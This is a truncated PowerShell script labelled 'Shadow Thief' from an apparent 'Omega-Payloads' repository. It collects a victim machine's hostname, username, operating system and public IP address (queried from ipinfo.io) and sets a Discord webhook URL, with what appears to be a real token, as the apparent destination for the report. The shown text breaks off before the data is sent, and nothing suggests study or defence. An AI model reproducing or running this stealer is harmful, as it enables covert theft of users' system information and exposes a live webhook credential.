# ==========================================
# PROJECT OMEGA: SHADOW THIEF (DISCORD)
# REPO: Omega-Payloads
# ==========================================

try {
    $pcName = hostname
    $userName = [Environment]::UserName
    $os = (Get-WmiObject Win32_OperatingSystem).Caption
    $ip = (Invoke-RestMethod http://ipinfo.io/ip).Trim()

    # আপনার ডিসকর্ড লিঙ্কটি এখানে থাকবে
    $discordUrl = "https://discord.com/api/webhooks/1495123371019599944/IclFclIqt3Av8YlV91z6QWrvuLd7JoYodknUqGSqn38q0t4gvHEfJQJPi5Qsguvu_R2x" 

    $report = "